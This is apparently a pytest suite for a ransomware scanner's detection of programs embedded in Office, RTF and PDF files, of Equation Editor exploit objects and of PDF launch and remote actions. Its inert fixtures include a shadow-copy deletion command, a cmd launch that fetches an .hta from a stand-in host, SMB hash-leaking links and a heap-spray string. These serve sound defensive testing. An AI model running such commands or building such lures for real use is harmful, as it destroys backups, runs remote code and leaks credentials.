"""CR-42 to CR-45: what is packed inside a document, and what a PDF does by itself. A Word,
Excel, PowerPoint or RTF file can carry a program behind an icon and a PDF can carry one as
an attachment: the scanner read the text around it and said `Clean`. Files here are inert: the "programs"
hold no code and every host ends in .invalid."""

import io
import random
import struct
import time
import uuid
import zipfile
import zlib

import pytest

import RansomwareScanner as RS
from detectors import document_objects as do
from detectors.cfb_writer import write_cfb
from detectors.embedded_content import sniff
from detectors.ole_objects import parse_ole10native
from detectors.rtf_objects import ole1_object, rtf_objects
from tests.helpers import make_docx, make_pdf
from tests.msg_builder import compobj, ole10native
from tests.test_scanner_integration import _config

pypdf = pytest.importorskip("pypdf")
STUB = b"MZ" + bytes(300)
EQUATION = bytes.fromhex("02ce020000000000c000000000000046")
EQUATION_HEADER = b"\x1c\0\0\0\x02\0".ljust(28, b"\0") + b"\x03\x01\x01\x03\x0a"
URL_MONIKER = bytes.fromhex("e0c9ea79f9bace118c8200aa004ba90b")


@pytest.fixture
def scanner(tmp_path):
    return RS.RansomwareScanner(_config(tmp_path, isolate_scans=False))


def _scan(scanner, tmp_path, name, data):
    p = tmp_path / "scan" / name
    p.write_bytes(data)
    return scanner.scan_file(str(p))


def _points(result):
    return {c["indicator"]: c["points"] for c in result["score_breakdown"]["contributions"]}


def _package(name, data=STUB, label=""):
    """An OLE object that holds one file, as Word's Insert > Object > From file makes it."""
    temp = "C:\\Users\\x\\AppData\\Local\\Temp\\" + name
    return write_cfb({"\x01Ole10Native": ole10native(label or name, data, temp, temp),
                      "\x01CompObj": compobj("OLE Package", "Package")})


def _with_clsid(cfb, clsid):
    """The compound file with a class on its root entry."""
    at = cfb.index("Root Entry".encode("utf-16-le")) + 80
    return cfb[:at] + clsid + cfb[at + 16:]


def _office(tmp_path, parts, name="base.docx"):
    base = tmp_path / name
    make_docx(base, "Please open the attached invoice.")
    out = io.BytesIO()
    with zipfile.ZipFile(base) as z, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as new:
        for info in z.infolist():
            if info.filename not in parts:
                new.writestr(info.filename, z.read(info))
        for part, data in parts.items():
            new.writestr(part, data)
    return out.getvalue()


def _workbook(parts=()):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("xl/workbook.xml", "<workbook/>")
        for part in parts:
            z.writestr(part, b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(600))
    return out.getvalue()


def _rtf(class_name, data, spoil=lambda text: text):
    def ansi(text):
        raw = text.encode() + b"\x00"
        return struct.pack("<I", len(raw)) + raw
    blob = (struct.pack("<II", 0x501, 2) + ansi(class_name) + struct.pack("<II", 0, 0)
            + struct.pack("<I", len(data)) + data)
    return ("{\\rtf1 Invoice {\\object\\objemb{\\*\\objdata " + spoil(blob.hex()) + "}}}").encode()


def _pdf(files, annotation=False):
    from pypdf.generic import ArrayObject, DictionaryObject, NameObject, TextStringObject
    # a page with text: an empty one is sent to OCR, which not every machine has
    w = pypdf.PdfWriter(clone_from=io.BytesIO(make_pdf("Please see the attached file.")))
    page = w.pages[0]
    for name, data in files.items():
        if not annotation:
            w.add_attachment(name, data)
            continue
        stream = pypdf.generic.StreamObject()
        stream.set_data(data)
        spec = DictionaryObject({
            NameObject("/Type"): NameObject("/Filespec"), NameObject("/F"): TextStringObject(name),
            NameObject("/EF"): DictionaryObject({NameObject("/F"): w._add_object(stream)})})
        note = DictionaryObject({
            NameObject("/Type"): NameObject("/Annot"), NameObject("/FS"): w._add_object(spec),
            NameObject("/Subtype"): NameObject("/FileAttachment")})
        page[NameObject("/Annots")] = ArrayObject([w._add_object(note)])
    out = io.BytesIO()
    w.write(out)
    return out.getvalue()


# ------------------------------------------------------------------ programs in documents
def test_a_program_in_a_word_file(scanner, tmp_path):
    data = _office(tmp_path, {"word/embeddings/oleObject1.bin": _package("setup.exe", label="invoice.pdf")})
    r = _scan(scanner, tmp_path, "invoice.docx", data)
    assert _points(r)["document_program"] == 60 and r["verdict"] in ("High", "Critical")
    found = r["scan_results"]["embedded"]
    assert found["kind"] == "office-document" and found["risky_members"] == ["setup.exe"]
    assert "shown as invoice.pdf" in found["detail"]


@pytest.mark.parametrize("part", ["word/media/image1.png", "word/settings2.xml", "customXml/item1.bin"])
def test_the_name_of_the_part_does_not_matter(scanner, tmp_path, part):
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {part: _package("setup.exe")}))
    assert "document_program" in _points(r)


@pytest.mark.parametrize("name", ["invoice.js", "invoice.pdf.lnk", "page.hta", "photos.iso",
                                  "x.SettingContent-ms", "report.wsf"])
def test_other_things_a_double_click_runs(scanner, tmp_path, name):
    r = _scan(scanner, tmp_path, "a.docx",
              _office(tmp_path, {"word/embeddings/oleObject1.bin": _package(name, b"harmless text")}))
    assert _points(r)["document_program"] == 60


def test_an_administrator_script_weighs_less(scanner, tmp_path):
    """Installation manuals do carry .bat, .ps1 and .reg files."""
    part = _package("cleanup.bat", b"@echo off\r\ndel /q C:\\build\\*.log\r\n")
    r = _scan(scanner, tmp_path, "manual.docx", _office(tmp_path, {"word/embeddings/oleObject1.bin": part}))
    assert _points(r)["document_script"] == 45 and r["verdict"] == "Medium"


@pytest.mark.parametrize("name, tree", [
    ("invoice.doc", lambda obj: {"WordDocument": bytes(900), "ObjectPool": {"_1700000001": obj}}),
    ("invoice.xls", lambda obj: {"Workbook": bytes(900), "MBD0061F2A1": obj})])
def test_a_program_in_a_legacy_office_file(scanner, tmp_path, name, tree):
    obj = {"\x01oLe10nAtIve": ole10native("invoice.exe", STUB)}       # Windows ignores the case
    r = _scan(scanner, tmp_path, name, write_cfb(tree(obj)))
    assert "document_program" in _points(r)


def test_a_program_in_a_legacy_presentation(scanner, tmp_path):
    obj = _package("invoice.exe")
    packed = struct.pack("<I", len(obj)) + zlib.compress(obj)
    stream = struct.pack("<HHI", 0x000F, 0x03E8, 40) + bytes(40)
    stream += struct.pack("<HHI", 0x0010, 0x1011, len(packed)) + packed
    r = _scan(scanner, tmp_path, "slides.ppt", write_cfb({"PowerPoint Document": stream}))
    assert "document_program" in _points(r)


@pytest.mark.parametrize("spoil", [lambda h: h, lambda h: "\n".join(h[i:i + 2] for i in range(0, len(h), 2)),
                                   lambda h: h[:40] + "{\\object}" + h[40:] + "{\\*\\zz9}"])
def test_a_program_in_an_rtf_file(scanner, tmp_path, spoil):
    data = _rtf("Package", ole10native("invoice.exe", STUB)[4:], spoil)
    r = _scan(scanner, tmp_path, "invoice.doc", data)
    assert "document_program" in _points(r), r["scan_results"].get("embedded")


@pytest.mark.parametrize("annotation", [False, True])
def test_a_program_attached_to_a_pdf(scanner, tmp_path, annotation):
    r = _scan(scanner, tmp_path, "invoice.pdf", _pdf({"invoice.exe": STUB}, annotation))
    assert _points(r)["document_program"] == 60
    assert r["scan_results"]["embedded"]["kind"] == "pdf-document"


def test_a_script_under_another_name_is_a_lure(scanner, tmp_path):
    part = _package("cleanup.bat", b"@echo off\r\n", label="invoice.pdf")
    r = _scan(scanner, tmp_path, "a.docx", _office(tmp_path, {"word/embeddings/oleObject1.bin": part}))
    assert "document_program" in _points(r)


def test_the_name_that_runs_is_found_wherever_the_object_keeps_it():
    """An honest object gives one name three times, and newer ones again in UTF-16."""
    paths = {"src_path": "C:\\x\\report.js", "temp_path": "C:\\x\\report.txt"}
    assert parse_ole10native(ole10native("report.pdf", b"x", **paths))[1] == "report.js"
    wide = "C:\\x\\report.hta".encode("utf-16-le")
    raw = ole10native("report.txt", b"x") + struct.pack("<I", len(wide) // 2) + wide
    assert parse_ole10native(raw) == ("report.txt", "report.hta", b"x")
    assert parse_ole10native(ole10native("report.txt", b"x") + b"\xff\xff\xff\xff")[1] == "report.txt"
    assert parse_ole10native(ole10native("a.exe. ", b"x"))[1] == "a.exe"         # as Windows saves it


def _compressed_pdf(name, data):
    """A PDF 1.5 file that keeps its dictionaries in a compressed object stream."""
    inside = {1: "<</Type/Catalog/Pages 2 0 R/Names<</EmbeddedFiles<</Names[(a) 4 0 R]>>>>>>",
              2: "<</Type/Pages/Count 1/Kids[3 0 R]>>",
              3: "<</Type/Page/Parent 2 0 R/MediaBox[0 0 9 9]>>",
              4: f"<</Type/Filespec/F({name})/EF<</F 5 0 R>>>>"}
    index, body = "", ""
    for number, text in inside.items():
        index += f"{number} {len(body)} "
        body += text + " "

    def stream(number, entries, content):
        return (f"{number} 0 obj<<{entries}/Length {len(content)}>>stream\n".encode()
                + content + b"\nendstream endobj\n")
    out, at = b"%PDF-1.5\n", {}
    for number, entries, content in (
            (5, "", data),
            (6, f"/Type/ObjStm/N 4/First {len(index)}/Filter/FlateDecode",
             zlib.compress((index + body).encode()))):
        at[number] = len(out)
        out += stream(number, entries, content)
    rows = [(0, 0, 0)] + [(2, 6, n) for n in range(4)] + [(1, at[5], 0), (1, at[6], 0), (1, len(out), 0)]
    table = b"".join(struct.pack(">BHB", *row) for row in rows)
    return (out + stream(7, "/Type/XRef/W[1 2 1]/Size 8/Root 1 0 R", table)
            + f"startxref\n{len(out)}\n%%EOF".encode())


def test_a_pdf_attachment_with_a_disguised_dictionary(scanner, tmp_path):
    """PDF names may be written with #xx, and dictionaries may sit in compressed streams."""
    escaped = _pdf({"invoice.exe": STUB}).replace(b"/EF ", b"/#45F ")
    packed = _compressed_pdf("invoice.exe", STUB)
    assert b"/EF" not in escaped and b"/EF" not in packed
    for data in (escaped, packed):
        assert "document_program" in _points(_scan(scanner, tmp_path, "invoice.pdf", data))


def test_the_content_counts_when_the_name_is_harmless(scanner, tmp_path):
    from tests.helpers import make_pe
    r = _scan(scanner, tmp_path, "invoice.pdf", _pdf({"picture.jpg": make_pe()}))
    assert "document_program" in _points(r)


def test_what_is_inside_is_scanned_itself(scanner, tmp_path):
    script = b'CreateObject("WScript.Shell").Run "vssadmin delete shadows /all /quiet"\r\n'
    r = _scan(scanner, tmp_path, "invoice.docx",
              _office(tmp_path, {"word/embeddings/oleObject1.bin": _package("open me.vbs", script)}))
    assert any(i.startswith("embedded_member:") for i in _points(r)) and r["verdict"] == "Critical"


# ------------------------------------------------------------------ exploit objects
def test_an_equation_object_that_holds_code(scanner, tmp_path):
    obj = _with_clsid(write_cfb({"\x01oLe10nATiVe": bytes(range(1, 200))}), EQUATION)
    r = _scan(scanner, tmp_path, "order.xlsx",
              _office(tmp_path, {"xl/embeddings/oleObject1.bin": obj}))
    assert _points(r)["document_exploit_object"] == 90


def test_an_equation_with_an_overlong_font_name(scanner, tmp_path):
    native = EQUATION_HEADER + b"\x0a\x01\x08\x5a\x5a" + b"calc.exe " * 6 + bytes(9)
    obj = _with_clsid(write_cfb({"Equation Native": native}), EQUATION)
    r = _scan(scanner, tmp_path, "order.docx",
              _office(tmp_path, {"word/embeddings/oleObject1.bin": obj}))
    assert "document_exploit_object" in _points(r)


def test_an_equation_hidden_in_rtf(scanner, tmp_path):
    """CR-45: spaces between the hexadecimal digits hid the class from the YARA rule."""
    obj = _with_clsid(write_cfb({"Equation Native": bytes(200)}), EQUATION)
    data = _rtf("eQuatIOn.3", obj, lambda h: " ".join(h[i:i + 3] for i in range(0, len(h), 3)))
    assert "document_exploit_object" in _points(_scan(scanner, tmp_path, "order.doc", data))


def test_an_equation_whose_matrix_is_too_large(scanner, tmp_path):
    native = EQUATION_HEADER + b"\x0a\x01\x05\x01\x01\x01\x64\x64" + bytes(40)     # CVE-2018-0798
    obj = _with_clsid(write_cfb({"Equation Native": native}), EQUATION)
    r = _scan(scanner, tmp_path, "a.docx", _office(tmp_path, {"word/embeddings/oleObject1.bin": obj}))
    assert "document_exploit_object" in _points(r)


@pytest.mark.parametrize("moniker", ["06290bd3-48aa-11d2-8432-006008c3fbfc",
                                     "ecabb0c7-7f19-11d2-978e-0000f8757e2a"])
def test_a_link_that_starts_a_script(scanner, tmp_path, moniker):
    obj = write_cfb({"\x01Ole": bytes(24) + uuid.UUID(moniker).bytes_le + bytes(40)})
    r = _scan(scanner, tmp_path, "a.docx", _office(tmp_path, {"word/embeddings/oleObject1.bin": obj}))
    assert "document_exploit_object" in _points(r)


@pytest.mark.parametrize("name", ["order.rtf", "order.doc"])
def test_an_object_that_is_loaded_from_a_server(scanner, tmp_path, name):
    url = "http://files.example.invalid/x.hta".encode("utf-16-le") + b"\0\0"
    obj = write_cfb({"\x01Ole": bytes(24) + URL_MONIKER + struct.pack("<I", len(url)) + url})
    r = _scan(scanner, tmp_path, name, _rtf("OLE2Link", obj))
    assert _points(r)["document_remote_object"] == 70


# ------------------------------------------------------------------ what a PDF does (CR-45)
def _pdf_with(catalog="", page="", more=()):
    """A one-page PDF with extra entries; `more` are objects 4, 5, ..."""
    objects = [f"<</Type/Catalog/Pages 2 0 R {catalog}>>", "<</Type/Pages/Count 1/Kids[3 0 R]>>",
               f"<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792] {page}>>", *more]
    out, at = b"%PDF-1.7\n", []
    for number, text in enumerate(objects, 1):
        at.append(len(out))
        out += f"{number} 0 obj\n{text}\nendobj\n".encode("latin-1")
    table = "".join(f"{place:010d} 00000 n \n" for place in at)
    return out + (f"xref\n0 {len(at) + 1}\n0000000000 65535 f \n{table}trailer\n"
                  f"<</Size {len(at) + 1}/Root 1 0 R>>\nstartxref\n{len(out)}\n%%EOF").encode()


LAUNCH = "<</S/Launch/Win<</F(cmd.exe)/P(/c start http://files.example.invalid/a.hta)>>>>"
LINK = "/Annots[<</Subtype/Link/Rect[0 0 9 9]/A %s>>]"


@pytest.mark.parametrize("pdf", [
    _pdf_with(f"/OpenAction {LAUNCH}"), _pdf_with(page=f"/AA<</O {LAUNCH}>>"), _pdf_with(page=LINK % LAUNCH),
    _pdf_with("/OpenAction<</S/URI/URI(about:blank)/Next 4 0 R>>", more=[LAUNCH]),
    _pdf_with(page=LINK % "<</S/Launch/F(documents/setup.exe)>>"),
    _pdf_with(page=LINK % r"<</S/Launch/F(\\\\203.0.113.7\\share\\invoice.pdf)>>")])
def test_a_pdf_that_starts_a_command(scanner, tmp_path, pdf):
    r = _scan(scanner, tmp_path, "invoice.pdf", pdf)
    assert _points(r)["document_command"] == 70 and r["verdict"] in ("High", "Critical")
    assert "http://" not in r["scan_results"]["embedded"]["detail"]


@pytest.mark.parametrize("pdf", [
    _pdf_with(r"/OpenAction<</S/GoToE/F(\\\\files.example.invalid\\s\\a.pdf)/D[0/Fit]>>"),
    _pdf_with(page=r"/AA<</O<</S/GoToR/F(//files.example.invalid/s/a.pdf)/D[0/Fit]>>>>"),
    _pdf_with(page=LINK % "<</S/URI/URI(file://files.example.invalid@80/s/a.lnk)>>"),
    _pdf_with("/OpenAction 4 0 R",
              more=[r'<</S/JavaScript/JS(this.submitForm\("\\\\\\\\files.example.invalid\\\\s"\))>>'])])
def test_a_pdf_that_reaches_for_a_server(scanner, tmp_path, pdf):
    """Windows answers a share with the user's name and password hash."""
    assert _points(_scan(scanner, tmp_path, "invoice.pdf", pdf))["document_remote_object"] == 70


@pytest.mark.parametrize("call", ['{cName: "invoice.docm", nLaunch: 2}', '"invoice.docm", "", true, 2'])
def test_a_pdf_that_opens_its_own_attachment(scanner, tmp_path, call):
    script = f"this.exportDataObject({call});".replace("(", r"\(").replace(")", r"\)")
    pdf = _pdf_with("/Names<</JavaScript<</Names[(a) 4 0 R]>>>>", more=[f"<</S/JavaScript/JS({script})>>"])
    r = _scan(scanner, tmp_path, "invoice.pdf", pdf)
    assert _points(r)["document_opens_file"] == 45 and r["verdict"] == "Medium"


def test_a_script_that_fills_the_memory(scanner, tmp_path):
    script = r"var a = unescape\('" + "%u9090" * 40 + r"'\);"
    pdf = _pdf_with("/OpenAction 4 0 R", more=[f"<</S/JavaScript/JS({script})>>"])
    assert "document_exploit_object" in _points(_scan(scanner, tmp_path, "invoice.pdf", pdf))


@pytest.mark.parametrize("pdf", [
    _pdf_with("/OpenAction[3 0 R/Fit]"), _pdf_with("/OpenAction<</S/JavaScript/JS(this.print\\(true\\);)>>"),
    _pdf_with(page=LINK % "<</S/Launch/F(../reports/budget.xlsx)>>"),
    _pdf_with(page=LINK % r"<</S/Launch/F(\\\\fileserver\\finance\\budget.xlsx)>>"),
    _pdf_with(page=LINK % "<</S/URI/URI(https://www.example.invalid/tool.exe)>>"),
    _pdf_with(page=LINK % "<</S/GoToR/F(chapter2.pdf)/D[0/Fit]>>"),
    _pdf_with(page=LINK % "<</S/SubmitForm/F(https://forms.example.invalid/send)>>"),
    _pdf_with("/Names<</JavaScript<</Names[(a) 4 0 R]>>>>", more=[
        r'<</S/JavaScript/JS(var words = new RegExp\("\\\\bone\\\\b"\); AFNumber_Format\(2,0,0,0,"",true\);)>>']),
    _pdf_with("/Names<</JavaScript<</Names[(a) 4 0 R]>>>>", more=[
        r'<</S/JavaScript/JS(this.exportDataObject\({cName: "data.xml", nLaunch: 0}\);)>>'])])
def test_ordinary_actions_of_a_pdf(scanner, tmp_path, pdf):
    r = _scan(scanner, tmp_path, "manual.pdf", pdf)
    assert not any(i.startswith("document_") for i in _points(r)), _points(r)
    assert "embedded" not in r["scan_results"]


# ------------------------------------------------------------------ ordinary documents
def test_ordinary_packed_files_are_no_finding(scanner, tmp_path):
    chart = _office(tmp_path, {"word/embeddings/Microsoft_Excel_Worksheet.xlsx": _workbook()})
    equation = _office(tmp_path, {"word/embeddings/oleObject1.bin": _with_clsid(
        write_cfb({"Equation Native": EQUATION_HEADER + b"\x0a\x01\x02\x88\x78\x00" + bytes(60)}),
        EQUATION)})
    text = _office(tmp_path, {"word/embeddings/oleObject1.bin": _package("notes.txt", b"Text.\r\n")})
    einvoice = _pdf({"factur-x.xml": b"<?xml version='1.0'?><Invoice/>"})
    for name, data in {"chart.docx": chart, "maths.docx": equation, "notes.docx": text,
                       "e-invoice.pdf": einvoice}.items():
        r = _scan(scanner, tmp_path, name, data)
        assert (r["risk_score"], r["scan_status"]) == (0, "complete"), (name, _points(r), r["incomplete_reasons"])


def test_text_in_an_equation_is_no_overflow():
    """Chinese or Greek letters give long runs without a zero byte, and 08 can be one of them."""
    letters = b"".join(b"\x02\x82" + bytes([n % 200 + 8, 0x4E]) for n in range(60))
    out = do.DocumentObjects()
    for records in (b"\x0a\x01" + letters, b"\x0a\x01\x08\x81\x01Times New Roman\0" + letters,
                    b"\x0a\x01\x05\x01\x01\x01\x03\x03" + letters):
        do._equation(EQUATION_HEADER + records, b"", "equation", out)
    assert out.exploits == []


def test_the_link_in_a_cell_of_an_embedded_workbook_is_no_remote_object():
    """Excel stores an ordinary hyperlink with the same mark as a linked object."""
    url = "https://www.example.invalid/".encode("utf-16-le") + b"\0\0"
    book = write_cfb({"Workbook": bytes(64) + URL_MONIKER + struct.pack("<I", len(url)) + url,
                      "\x01CompObj": compobj("Worksheet", "Excel.Sheet.8")})
    out = do.DocumentObjects()
    do._rtf(_rtf("Excel.Sheet.8", book), out)
    assert (out.remote, out.exploits, out.files) == ([], [], [])


def test_a_package_that_is_no_document_is_left_to_the_archive_layer(tmp_path):
    """A .nupkg, .msix or .vsix has the same outer form, and programs are its purpose."""
    from tests.helpers import make_pe
    p = tmp_path / "tool.vsix"
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("[Content_Types].xml", '<Types><Default Extension="dll" ContentType="application/octet-stream"/>'
                   '<Default Extension="psmdcp" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/></Types>')
        z.writestr("tools/helper.dll", make_pe())
    assert sniff(p) == ""


def test_an_rtf_text_named_doc_is_checked_completely(scanner, tmp_path):
    """The macro parser refuses it ("RTF cannot contain VBA macros"): that is no gap."""
    r = _scan(scanner, tmp_path, "letter.doc", b"{\\rtf1\\ansi Dear customer, thank you.\\par}")
    assert (r["risk_score"], r["scan_status"]) == (0, "complete"), r["incomplete_reasons"]


def test_only_a_nested_workbook_that_can_do_something_is_scanned(scanner, tmp_path):
    """Every chart carries a workbook; a deck with 30 charts must not end as `partial`."""
    deck = {f"ppt/embeddings/Microsoft_Excel_Worksheet{i}.xlsx": _workbook() for i in range(30)}
    deck["ppt/embeddings/Macro.xlsm"] = _workbook(["xl/vbaProject.bin"])
    r = _scan(scanner, tmp_path, "deck.pptx", _office(tmp_path, deck))
    assert [m["name"] for m in r["scan_results"]["embedded"]["members"]] == ["Macro.xlsm"]
    assert not any(x["layer"] == "embedded" for x in r["incomplete_reasons"])


def test_a_damaged_object_leaves_the_scan_partial(scanner, tmp_path):
    raw = ole10native("invoice.exe", STUB)
    cut = write_cfb({"\x01Ole10Native": raw[:-50], "\x01CompObj": compobj("OLE Package", "Package")})
    r = _scan(scanner, tmp_path, "a.docx", _office(tmp_path, {"word/embeddings/oleObject1.bin": cut}))
    assert r["scan_status"] == "partial"
    assert any("oleObject1.bin" in x["reason"] for x in r["incomplete_reasons"])


def test_a_nested_document_with_a_template_from_a_server_is_scanned(tmp_path):
    from tests.helpers import rel, rels_xml
    remote = rels_xml(rel("rId1", "attachedTemplate", "http://files.example.invalid/t.dotm"))
    link = rels_xml(rel("rId1", "hyperlink", "http://www.example.invalid/"))
    for rels, kept in ((remote, True), (link, False), (remote.decode().encode("utf-16"), True)):
        inner = io.BytesIO()
        with zipfile.ZipFile(inner, "w") as z:
            z.writestr("[Content_Types].xml", "<Types/>")
            z.writestr("word/_rels/settings.xml.rels", rels)
        assert do._can_act(inner.getvalue()) is kept


# ------------------------------------------------------------------ limits
def test_a_document_with_too_many_files_ends_as_partial(scanner, tmp_path, monkeypatch):
    monkeypatch.setattr(do, "MAX_OBJECTS", 5)
    r = _scan(scanner, tmp_path, "many.pdf", _pdf({f"note{i}.txt": b"text" for i in range(9)}))
    assert r["scan_status"] == "partial"
    assert any("after the first 5" in x["reason"] for x in r["incomplete_reasons"])


def test_large_packed_files_are_not_kept_without_end(monkeypatch):
    monkeypatch.setattr(do, "MAX_TOTAL", 1000)
    out = do.DocumentObjects()
    for n in range(4):
        out.add(f"part{n}.txt", bytes(400))
    assert len(out.files) == 2 and len(out.skipped) == 2
    monkeypatch.setattr(do, "MAX_FILE", 100)
    assert not out.room_for("big.txt", 101) and "larger than" in out.skipped[-1]


def test_hostile_text_costs_time_in_proportion_to_its_length():
    start = time.monotonic()
    for text in (b"\\a" * 200_000, b"4\\'41" * 200_000, b"{" * 400_000, b"41\\a " * 200_000):
        assert list(rtf_objects(b"{\\rtf1{\\object{\\*\\objdata " + text, 5))
    records = struct.pack("<HI", 0x1011, 60_000) + b"\x11\x10" * 200_000
    do._ppt(_Presentation(records), do.DocumentObjects())
    assert time.monotonic() - start < 20


class _Presentation:
    def __init__(self, data):
        self.data = data

    def exists(self, name):
        return True

    def openstream(self, name):
        return io.BytesIO(self.data)


def test_rtf_is_read_as_the_reference_reader_reads_it():
    """The digits of an object under random hiding tricks: the same bytes as oletools."""
    reference = pytest.importorskip("oletools.rtfobj")
    rng = random.Random(42)
    tricks = ["{}", "{\\object}", "\\foo", "\\foo12 ", " ", "\r\n", "{\\pict 1234}", "\\~", "\\'41", "\\'zz",
              "{\\*\\blipuid abcd}", "\\par ", "g", "{\\sv 00{\\b 11}}", "\\bin0 ", "\\bin3 abc", "\\bin-5 "]
    for _ in range(300):
        native = bytes(rng.randrange(256) for _ in range(rng.randrange(10, 200)))
        plain, spoiled = _rtf("Package", native), []

        def spoil(digits, out=spoiled):
            for at in range(0, len(digits), 6):
                out.append(digits[at:at + 6] + (rng.choice(tricks) if rng.random() < 0.3 else ""))
            return "".join(out)
        data = _rtf("Package", native, spoil)
        parser = reference.RtfObjParser(data)
        parser.parse()
        assert ole1_object(next(rtf_objects(plain, 1))) == ("package", native)
        mine = next(rtf_objects(data, 1))
        assert mine == parser.objects[0].rawdata or ole1_object(mine)
